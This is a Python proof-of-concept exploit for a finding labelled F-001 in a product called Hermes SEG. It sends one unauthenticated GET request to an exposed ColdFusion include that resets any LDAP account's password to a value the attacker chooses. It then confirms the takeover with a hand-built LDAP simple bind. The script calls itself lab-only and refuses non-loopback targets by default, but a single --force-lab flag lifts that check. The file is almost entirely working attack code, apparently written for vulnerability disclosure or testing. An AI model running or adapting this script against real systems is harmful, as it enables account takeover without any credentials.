#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
F-001 — Unauthenticated arbitrary LDAP password reset
=====================================================

Hermes SEG 261102, CWE-306. LAB ONLY.

The include `user-auth/inc/ldap_modify_user_password.cfm` is directly reachable
under the public `/user-auth/` prefix and reads `ldapUsername`, `ldapOU` and
`newPassword` from the request scope. One GET performs a privileged `ldapmodify`.

This script sends the request and then proves the write with a real LDAP simple
bind using the attacker-chosen password. It refuses non-loopback targets unless
--force-lab is given.

Usage:
  python3 f001_ldap_password_reset.py --user alice@lab.local --new-password 'PocPass123!a'
  python3 f001_ldap_password_reset.py --ldap 127.0.0.1:389 --ou users
"""

import argparse
import socket
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

LOOPBACK = {"127.0.0.1", "localhost", "::1"}
DEFAULT_BASE = "http://127.0.0.1:8888"
DEFAULT_LDAP = "127.0.0.1:389"


def guard(base, force):
    host = urllib.parse.urlparse(base).hostname
    if host not in LOOPBACK and not force:
        sys.exit("refusing non-loopback target %r (use --force-lab for an isolated lab)" % host)
    return base.rstrip("/")


def http_get(url, timeout=30):
    req = urllib.request.Request(url, headers={"User-Agent": "hermes-lab-poc-f001/1.0"})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, "ERROR: %s" % e


def ber_len(n):
    if n < 0x80:
        return bytes([n])
    raw = n.to_bytes((n.bit_length() + 7) // 8, "big")
    return bytes([0x80 | len(raw)]) + raw


def tlv(tag, value):
    return bytes([tag]) + ber_len(len(value)) + value


def ldap_simple_bind(hostport, dn, password, timeout=5):
    """Minimal LDAPv3 simple bind: returns True when resultCode == 0."""
    host, _, port = hostport.partition(":")
    port = int(port or 389)
    msg = tlv(
        0x30,
        tlv(0x02, b"\x01")
        + tlv(0x60, tlv(0x02, b"\x03") + tlv(0x04, dn.encode()) + tlv(0x80, password.encode())),
    )
    try:
        with socket.create_connection((host, port), timeout=timeout) as s:
            s.sendall(msg)
            return b"\x0a\x01\x00" in s.recv(512)
    except OSError:
        return False


def main():
    p = argparse.ArgumentParser(description="F-001 lab PoC (isolated lab only)")
    p.add_argument("--base", default=DEFAULT_BASE)
    p.add_argument("--ldap", default=DEFAULT_LDAP, help="LDAP host:port for the bind check")
    p.add_argument("--user", default="alice@lab.local", help="target cn / mailbox address")
    p.add_argument("--ou", default="users")
    p.add_argument("--new-password", default="PocPass123!a")
    p.add_argument("--timeout", type=int, default=40)
    p.add_argument("--force-lab", action="store_true")
    args = p.parse_args()
    base = guard(args.base, args.force_lab)

    query = urllib.parse.urlencode(
        {"ldapUsername": args.user, "ldapOU": args.ou, "newPassword": args.new_password}
    )
    url = "%s/user-auth/inc/ldap_modify_user_password.cfm?%s" % (base, query)
    print("[*] GET %s" % url)
    status, body = http_get(url, args.timeout)
    print("[*] HTTP %s" % status)

    dn = "cn=%s,ou=%s,dc=hermes,dc=local" % (args.user, args.ou)
    ok = False
    for _ in range(5):
        if ldap_simple_bind(args.ldap, dn, args.new_password):
            ok = True
            break
        time.sleep(2)

    if ok:
        print("[+] PASS: LDAP bind for %s succeeded with the attacker-chosen password" % dn)
        print("[+] The unauthenticated request changed the account password")
        return 0
    print("[-] FAIL: bind with the new password did not succeed")
    print("    check LDAP reachability, the target cn, and the server error log")
    return 1


if __name__ == "__main__":
    sys.exit(main())
